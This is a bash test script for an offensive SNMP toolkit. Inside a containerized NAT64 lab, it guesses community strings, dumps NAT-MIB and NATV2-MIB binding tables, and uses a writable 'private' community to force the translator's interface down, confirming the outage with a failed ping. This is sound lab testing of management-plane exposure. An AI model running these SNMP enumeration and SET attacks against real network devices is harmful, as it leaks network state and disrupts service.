#!/usr/bin/env bash
# ptjanus6 NAT64 MANAGEMENT-PLANE impact test (SNMP / NAT-MIB + NATV2-MIB).
#
# Starts labs/nat64/snmp/nat64_snmp_agent.py on the `nat64` translator (IPv6/UDP 161),
# drives a live client6 -> server4 NAT64 flow (tayga SIIT + MASQUERADE), and verifies:
#   * snmp-recon             (public + private answer, bogus silent)        [attacker-observable]
#   * snmp-transition-enum   (NAT-MIB 123.1.9 + NATV2-MIB 234.1 leaked)     [attacker-observable]
#   * snmp-set-abuse         (private SET downs `nat64` TUN -> ping dies;   [attacker-observable
#                             public SET refused notWritable)                + lab-instrumented]
#
# Usage (after `sudo clab deploy -t nat64.clab.yml`):  sudo bash impact_snmp.sh
set -uo pipefail

LAB=ptjanus6-nat64
P="clab-${LAB}"
on()  { local n=$1; shift; docker exec "${P}-${n}" "$@"; }
onsh(){ local n=$1; shift; docker exec "${P}-${n}" sh -c "$*"; }
onbg(){ local n=$1; shift; docker exec -d "${P}-${n}" "$@"; }
PT="python3 -m ptjanus6"

NAT64_V6=2001:db8:64::1
CLIENT_V6=2001:db8:64::2
SERVER_V4=100.64.0.1
SRV64=64:ff9b::6440:1
MASQ_V4=100.64.0.254
FLOW_SPORT=47164

PASS=0; FAIL=0
ok(){ echo "  [PASS] $1"; PASS=$((PASS+1)); }
no(){ echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

# Bringing a TUN down flushes its connected/static routes; restore re-adds them.
restore_nat64(){
  onsh nat64 "ip link set nat64 up; ip addr replace 192.168.255.1 dev nat64; \
              ip route replace 192.168.0.0/16 dev nat64; ip -6 route replace 64:ff9b::/96 dev nat64"
}

echo "== facts =="
NAT64_MAC=$(on nat64 cat /sys/class/net/eth1/address | tr -d '\r')
echo "  NAT64/SNMP-agent ${NAT64_V6} (mac ${NAT64_MAC})  client6 ${CLIENT_V6}  srv64 ${SRV64}  MASQ ${MASQ_V4}"

on nat64 pkill -f 'tayga -d' 2>/dev/null || true
sleep 0.5
onbg nat64 sh -c 'tayga -d -c /etc/tayga.conf > /tmp/tayga.log 2>&1'
sleep 1.5
restore_nat64

onsh nat64 "pkill -f nat64_snmp_agent.py 2>/dev/null; true"
onbg nat64 python3 /opt/lab/snmp/nat64_snmp_agent.py --admin-ifindex 2 --admin-if nat64 --verbose
sleep 1.5

# ---------------------------------------------------------------- 0. generate live NAT64 state
echo "== generate real NAT64 state: client6 -> ${SRV64} (TCP sport ${FLOW_SPORT} + ICMP) =="
onsh nat64 "conntrack -F 2>/dev/null"
on client6 ping -c1 -W2 "$SRV64" >/dev/null 2>&1 || true
on client6 python3 -c "
import socket
s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('${CLIENT_V6}', ${FLOW_SPORT}))
s.settimeout(0.5)
try:
    s.connect(('${SRV64}', 80))
except Exception:
    pass
s.close()
" >/dev/null 2>&1
on client6 ping -c2 -W2 "$SRV64" >/dev/null 2>&1
sleep 1
CT_HAVE=$(onsh nat64 "conntrack -L -f ipv4 2>/dev/null | grep -c 'dst=${SERVER_V4}' | head -1")
if [ "${CT_HAVE:-0}" -ge 1 ]; then
  ok "real NAT64 conntrack binding(s) present (${CT_HAVE} entr(ies))"
else no "no conntrack binding generated on nat64"; fi

# ---------------------------------------------------------------- 1. snmp-recon
echo "== snmp-recon =="
on attacker $PT snmp snmp-recon -i eth1 --attack --i-am-authorized \
   --target "$NAT64_V6" --agent "$NAT64_V6" --agent-mac "$NAT64_MAC" \
   --communities "public,private,cable,cisco" --timeout 4 >/tmp/nat64-recon.log 2>&1
sed 's/^/    /' /tmp/nat64-recon.log
RECON=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/nat64-recon.log)
echo "$RECON" | grep -qE 'community=public' && ok "[attacker-observable] 'public' answered with sysDescr" || no "'public' did not answer"
echo "$RECON" | grep -qE 'community=private' && ok "[attacker-observable] 'private' answered (write community reachable)" || no "'private' did not answer"
echo "$RECON" | grep -qE 'community=(cable|cisco)' && no "bogus community answered" || ok "[attacker-observable] bogus communities silent"

# ---------------------------------------------------------------- 2. snmp-transition-enum
echo "== snmp-transition-enum --mib all (NAT-MIB + NATV2-MIB) =="
on client6 python3 -c "
import socket
s = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('${CLIENT_V6}', ${FLOW_SPORT}))
s.settimeout(0.5)
try:
    s.connect(('${SRV64}', 80))
except Exception:
    pass
s.close()
" >/dev/null 2>&1
sleep 0.5
on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
   --target "$NAT64_V6" --agent "$NAT64_V6" --agent-mac "$NAT64_MAC" \
   --community public --mib all --max-rows 50 --timeout 4 >/tmp/nat64-enum.log 2>&1
sed 's/^/    /' /tmp/nat64-enum.log
ENUM=$(sed 's/\x1b\[[0-9;]*m//g' /tmp/nat64-enum.log)
assert_in(){ if echo "$ENUM" | grep -qF "$1"; then ok "[attacker-observable] leaked row contains real $2 ($1)";
             else no "leaked rows missing $2 ($1)"; fi; }
assert_in "$FLOW_SPORT" "flow inner source port"
assert_in "$MASQ_V4"    "NAT64 public MASQUERADE address"
assert_in "$SERVER_V4"  "flow destination IPv4"
echo "$ENUM" | grep -q "1.3.6.1.2.1.123.1.9" && ok "[attacker-observable] NAT-MIB (123.1.9) dumped" || no "NAT-MIB missing"
echo "$ENUM" | grep -q "1.3.6.1.2.1.234.1"   && ok "[attacker-observable] NATV2-MIB (234.1) dumped" || no "NATV2-MIB missing"

# ---------------------------------------------------------------- 3. snmp-set-abuse
echo "== snmp-set-abuse =="
read_adminstatus(){
  on attacker $PT snmp snmp-transition-enum -i eth1 --attack --i-am-authorized \
     --target "$NAT64_V6" --agent "$NAT64_V6" --agent-mac "$NAT64_MAC" \
     --community public --base-oid "1.3.6.1.2.1.2.2.1.7" --max-rows 5 --timeout 4 2>/dev/null \
   | sed 's/\x1b\[[0-9;]*m//g' \
   | sed -n 's/.*1\.3\.6\.1\.2\.1\.2\.2\.1\.7\.2 = \([0-9][0-9]*\).*/\1/p' | head -1
}

PRE_ADMIN=$(read_adminstatus)
PRE_PING=$(on client6 ping -c2 -W2 "$SRV64" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
echo "  [attacker-observable] pre-SET ifAdminStatus.2=${PRE_ADMIN:-?} ; [lab-instrumented] client6 ping=${PRE_PING:-0}/2"

on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$NAT64_V6" --agent "$NAT64_V6" --agent-mac "$NAT64_MAC" \
   --community private --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/nat64-set-priv.log 2>&1
sed 's/^/    /' /tmp/nat64-set-priv.log
if grep -qiE 'accepted|error-?status 0|noError' /tmp/nat64-set-priv.log; then
  ok "[attacker-observable] private SET ACCEPTED (error-status 0)"
else no "private SET not accepted"; fi

sleep 1
POST_ADMIN=$(read_adminstatus)
if [ "${PRE_ADMIN:-1}" = "1" ] && [ "${POST_ADMIN:-0}" = "2" ]; then
  ok "[attacker-observable] follow-up GETBULK confirms ifAdminStatus.2 flipped 1->2"
else no "follow-up read did not confirm flip (pre=${PRE_ADMIN:-?} post=${POST_ADMIN:-?})"; fi

POST_PING=$(on client6 ping -c2 -W2 "$SRV64" 2>&1 | grep -oE '[0-9]+ received' | grep -oE '^[0-9]+')
POST_LINK=$(onsh nat64 "ip link show nat64 | head -1")
if ! echo "$POST_LINK" | grep -qE '<[^>]*\bUP\b[^>]*>' && [ "${PRE_PING:-0}" -ge 1 ] && [ "${POST_PING:-0}" -eq 0 ]; then
  ok "[lab-instrumented] nat64 TUN admin-DOWN and client6->server4 ping dropped ${PRE_PING}/2 -> ${POST_PING}/2"
else no "lab-instrumented DoS check failed (link=${POST_LINK} ping=${POST_PING:-0})"; fi

restore_nat64; sleep 0.5
on attacker $PT snmp snmp-set-abuse -i eth1 --attack --i-am-authorized \
   --target "$NAT64_V6" --agent "$NAT64_V6" --agent-mac "$NAT64_MAC" \
   --community public --oid "1.3.6.1.2.1.2.2.1.7.2" --value 2 --vtype int --timeout 4 \
   >/tmp/nat64-set-pub.log 2>&1
sed 's/^/    /' /tmp/nat64-set-pub.log
if grep -qiE 'refused|notWritable|error-?status 17|error-?status [1-9]' /tmp/nat64-set-pub.log; then
  ok "[attacker-observable] public (RO) SET REFUSED (non-zero error-status)"
else no "public SET not refused"; fi

REF_ADMIN=$(read_adminstatus)
if [ "${REF_ADMIN:-0}" = "1" ]; then
  ok "[attacker-observable] follow-up read shows ifAdminStatus.2 unchanged (1)"
else no "follow-up read changed unexpectedly (${REF_ADMIN:-?})"; fi

onsh nat64 "pkill -f nat64_snmp_agent.py 2>/dev/null; true"; restore_nat64

echo ""
echo "==================== NAT64 SNMP IMPACT RESULTS: ${PASS} passed, ${FAIL} failed ===================="
exit $(( FAIL > 0 ? 1 : 0 ))
